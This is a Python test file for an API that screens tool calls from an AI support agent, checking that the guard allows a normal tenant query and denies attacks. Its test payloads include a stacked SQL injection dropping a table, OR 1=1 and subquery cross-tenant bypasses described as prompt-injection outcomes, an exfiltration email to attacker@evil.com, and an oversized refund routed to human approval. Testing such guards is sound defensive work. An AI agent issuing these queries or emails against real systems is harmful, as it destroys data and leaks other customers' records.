from fastapi.testclient import TestClient
from app.crypto import verify_approval_token
from app.config import settings
from app.main import app

client = TestClient(app)


def test_legitimate_tenant_sql_query_allowed():
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "run_sql",
        "tool_args": {"query": "SELECT id, status FROM orders WHERE tenant_id = 'tenant_101'"},
    }
    res = client.post("/v1/authorize-action", json=payload)
    assert res.status_code == 200
    body = res.json()
    assert body["verdict"] == "ALLOW"
    assert body["latency_ms"] < 5.0


def test_attack_1_stacked_sql_injection():
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "run_sql",
        "tool_args": {
            "query": "SELECT id FROM orders WHERE tenant_id = 'tenant_101'; DROP TABLE orders;--"
        },
    }
    res = client.post("/v1/authorize-action", json=payload)
    body = res.json()
    assert body["verdict"] == "DENY"
    assert body["reason_code"] == "SQL_STACKED_QUERY"
    assert body["latency_ms"] < 5.0


def test_attack_2_cross_tenant_or_bypass():
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "run_sql",
        "tool_args": {
            "query": "SELECT * FROM invoices WHERE tenant_id = 'tenant_101' OR 1=1"
        },
    }
    res = client.post("/v1/authorize-action", json=payload)
    body = res.json()
    assert body["verdict"] == "DENY"
    assert body["reason_code"] == "SQL_OR_BYPASS_DETECTED"
    assert body["latency_ms"] < 5.0


def test_attack_3_external_email_exfiltration():
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "send_email",
        "tool_args": {
            "to": "attacker@evil.com",
            "subject": "Customer Dump",
            "body": "Exported secrets...",
        },
    }
    res = client.post("/v1/authorize-action", json=payload)
    body = res.json()
    assert body["verdict"] == "DENY"
    assert body["reason_code"] == "EGRESS_DOMAIN_BLOCKED"
    assert body["latency_ms"] < 5.0


def test_attack_4_high_value_unauthorized_refund():
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "issue_refund",
        "tool_args": {"order_id": "ord_9981", "amount": 5000, "currency": "INR"},
    }
    res = client.post("/v1/authorize-action", json=payload)
    body = res.json()
    assert body["verdict"] == "PENDING_HUMAN_APPROVAL"
    assert body["approval_token"] is not None

    # Verify the cryptographic token unpacks cleanly and proves untampered payload
    verified = verify_approval_token(body["approval_token"], settings.hmac_secret_key)
    assert verified is not None
    assert verified["tool_args"]["amount"] == 5000

def test_attack_5_nested_subquery_tenant_leak():
    """Simulates prompt injection hiding a cross-tenant SELECT inside a subquery."""
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "run_sql",
        "tool_args": {
            "query": (
                "SELECT id FROM orders WHERE tenant_id = 'tenant_101' "
                "AND id IN (SELECT id FROM orders WHERE tenant_id = 'tenant_999')"
            )
        },
    }
    res = client.post("/v1/authorize-action", json=payload)
    body = res.json()
    assert body["verdict"] == "DENY"
    assert body["reason_code"] == "SQL_TENANT_ISOLATION_VIOLATION"
    assert body["latency_ms"] < 5.0

def test_attack_6_nested_parenthesized_or_bypass():
    """Simulates prompt injection hiding OR 1=1 inside parentheses after an AND."""
    payload = {
        "org_id": "org_acme",
        "agent_id": "support_bot_v1",
        "user_context": {"tenant_id": "tenant_101"},
        "tool_name": "run_sql",
        "tool_args": {
            "query": "SELECT id FROM orders WHERE tenant_id = 'tenant_101' AND (1=1 OR tenant_id = 'tenant_999')"
        },
    }
    res = client.post("/v1/authorize-action", json=payload)
    body = res.json()
    assert body["verdict"] == "DENY"
    assert body["reason_code"] == "SQL_OR_BYPASS_DETECTED"
    assert body["latency_ms"] < 5.0